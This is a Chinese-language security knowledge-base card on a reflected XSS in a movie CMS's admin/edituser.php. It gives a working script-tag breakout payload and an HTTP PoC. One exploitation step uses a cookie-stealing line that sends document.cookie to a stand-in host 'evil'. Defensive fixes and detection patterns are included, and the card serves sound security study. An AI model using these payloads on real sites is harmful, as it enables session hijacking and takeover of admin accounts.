---
id: web-generic-xss-moviecms-admin-edituser-post-id-script-breakout
title: 电影 CMS admin/edituser.php 把 POST id 拼进 script 内 location.replace 字符串：</script>');<script> 闭合跳出，二次反射 XSS
type: scenario
domain: web
path: web/generic/xss
technique: edituser-post-id-script-context-breakout-xss
tags:
- php
- xss
- reflected-xss
- script-context
- script-tag-breakout
- post-parameter
- web
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T16:22:19+08:00'
  notes: 已对照原文与图05-06核对：admin/edituser.php type=edit 时 tiao('修改成功！','edituser.php?id='.$_POST['id']) 输出 <script type='text/javascript'>alert('修改成功！');location.replace('edituser.php?id=<id>');</script>；直接 id=<script>alert(/xss/)</script> 不弹窗（图05 响应；原文该图请求 Content-Length 48），改用 admin_aglevel=1&id=123</script>');<script>alert(/xss/)</script>(' 后成功弹窗 /xss/、页面残留 ');（图06）。卡内原理/触发条件/PoC 与原文一致。无版本/CVE，无 sources 字段，路径 web/generic/xss 合法，无比赛名；dedup2 判 new（0 duplicate/likely_duplicate/related）；dup-scan.json 无本篇 pair。未验证点：未实机复现，payload 尾部 (' 的字符按原文照录。
url: /docs/web/generic/xss/web-generic-xss-moviecms-admin-edituser-post-id-script-breakout/
draft: false
kb_aliases:
- edituser.php POST id XSS
- location.replace 字符串 XSS
- </script> 闭合注入 script
- script 上下文闭合脚本标签 XSS
- tiao 提示函数 XSS
- 电影CMS 后台 XSS
---

## 一句话结论

电影 CMS 管理端 `admin/edituser.php` 处理 `type=edit` 的 POST 时，把 `$_POST["id"]` 直接拼进提示函数 `tiao("修改成功！","edituser.php?id=".$_POST["id"])`，最终输出形如 `<script type='text/javascript'>alert('修改成功！');location.replace('edituser.php?id=<id>');</script>`；直接塞 `<script>alert(/xss/)</script>` 会因嵌套 `<script>` 破坏外层的闭合标签而不执行（页面把 `</script>` 当文本显示），需用 `id=123</script>');<script>alert(/xss/)</script>('` 先用 `</script>` 提前关闭外层 script、再注入自己的 `<script>` 块才成功（原文截图弹 `/xss/`，页首残留 `);` 文本）。

## 原理

- **source**：`if (($_GET["type"] == "edit") && $_POST) { $date = array("admin_aglevel" => $_POST["admin_aglevel"]); $updates = $cm->cmupdate($date, "admin_id='".$_POST["id"]."'", "d_adminuser"); ... echo tiao("修改成功！","edituser.php?id=".$_POST["id"]); ... else { echo tiao("修改失败,请重新修改！","edituser.php?id=".$_POST["id"]); ... } }`——成功与失败两个分支都把 `$_POST["id"]` 原样拼进 `tiao()` 的 URL 参数并输出。
- **sink 上下文（JavaScript 字符串，嵌在 `<script>` 块内）**：`tiao($msg,$url)` 输出
  ```html
  <script type='text/javascript'>alert('修改成功！');location.replace('edituser.php?id=<id>');</script>
  ```
  `id` 落点在 JS 单引号字符串内、且在 script 元素内部。
- **为什么 `<script>alert(/xss/)</script>` 失败**：浏览器 HTML 解析遇到 script 元素内容中的 `</script>`（哪怕是注入的一部分）会立刻结束当前脚本块；拼接后变成 `location.replace('edituser.php?id=<script>alert(/xss/)</script>');`——外层 JS 在 `</script>` 处被截断（未闭合字符串的语法错误被吞掉），后面的 `');</script>` 成文本，注入的 `<script>` 反而因位于已结束的 block 之后……实际原文现象是直接变成文本显示、不弹窗（截图响应 `location.replace('edituser.php?id=<script>alert(/xss/)</script>');`）。
- **绕过**：payload `admin_aglevel=1&id=123</script>');<script>alert(/xss/)</script>('`
  输出变为：`<script ...>alert('修改成功！');location.replace('edituser.php?id=123</script>');<script>alert(/xss/)</script>('');</script>`——第一个 `</script>` 提前终止外层脚本（内部语法错误无影响，不执行）；`');` 成文本；随后独立的 `<script>alert(/xss/)</script>` 正常执行弹窗；尾部 `('');</script>` 只是文本。
- **不依赖更新成功**：即使 `cmupdate` 因 `id` 里含引号/脚本导致 SQL 报错返回 false，失败分支同样拼 `$_POST["id"]`，XSS 照常触发（原文截图请求带 `PHPSESSID` 管理会话，返回 200 且弹窗）。

## 触发条件

- 目标电影 CMS 存在 `/admin/edituser.php`，处理 `?type=edit` 的 POST（`admin_aglevel`、`id`）；
- 攻击者能以管理员/有权限会话提交（或结合 CSRF/存储诱导形成自 XSS）；
- 响应中 `tiao()` 原样拼接 `$_POST["id"]` 进 `<script>` 内字符串（无 `htmlspecialchars`/`json_encode`）；
- 浏览器把 `</script>` 作为 script 结束标签处理（所有现代浏览器一致）。

## 利用步骤

1. 登录后台，进入 `edituser.php?type=edit`；
2. 先按常规试 `id=<script>alert(/xss/)</script>`：看到响应为 `location.replace('edituser.php?id=<script>alert(/xss/)</script>');` 不弹窗（嵌套 script 解析失效）；
3. 改用闭合 payload：POST body `admin_aglevel=1&id=123</script>');<script>alert(/xss/)</script>('`；
4. 响应 200，浏览器解析到注入的 `<script>` 块执行 `alert(/xss/)`（原文截图弹窗，页面顶部残留 `);`）；
5. 实际利用可换成窃取 Cookie/发起后台操作（`<script>new Image().src='//evil/'+document.cookie</script>`）。

## PoC

```http
POST /tuana/admin/edituser.php?type=edit HTTP/1.1
Host: 192.168.0.100
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<管理员会话>

admin_aglevel=1&id=123</script>');<script>alert(/xss/)</script>('
```

响应（原文截图）：

```html
<script type='text/javascript'>alert('修改成功！');location.replace('edituser.php?id=123</script>');<script>alert(/xss/)</script>('');</script>
```

（直接注入时：`<script type='text/javascript'>alert('修改成功！');location.replace('edituser.php?id=<script>alert(/xss/)</script>');</script>` 不执行。）

## 变体与关联

- **JS 上下文注入通则**：[[web-generic-xss-javascript-context-injection]]（字符串闭合、表达式位置、模板字符串）。
- **回调 URL 写进 script 块**：[[web-generic-oauth-login-callbackurl-script-context-xss]]（闭合引号注入或 `javascript://` 伪协议）。
- **同文 GET 参数直出反射 XSS**：[[web-generic-xss-moviecms-payreturn-orderid-echo-reflected]]。
- **其它 `tiao()`/JS 跳转提示型 XSS**：凡 `echo "<script>...location.replace('...".$input."...')...</script>"` 都是此上下文，`</script>` 闭合是通用破法。

## 检测与防御

- 输出到 JS 字符串时用 `json_encode($url, JSON_HEX_TAG|JSON_HEX_APOS|JSON_HEX_AMP|JSON_HEX_QUOT)`，或 `htmlspecialchars` 后不放进 script；
- 跳转地址用固定白名单/相对路径，不拼接用户输入；
- 后台表单加 CSRF Token、HttpOnly Cookie、CSP（禁内联脚本）；
- 检测：POST 体 `id` 含 `</script>`、`<script`、`alert(`；响应中出现拼接在 `location.replace('...` 内的 HTML 标签；
- 审计 `grep -rn "location\.replace"` + 找 `.` 拼接的输入源。
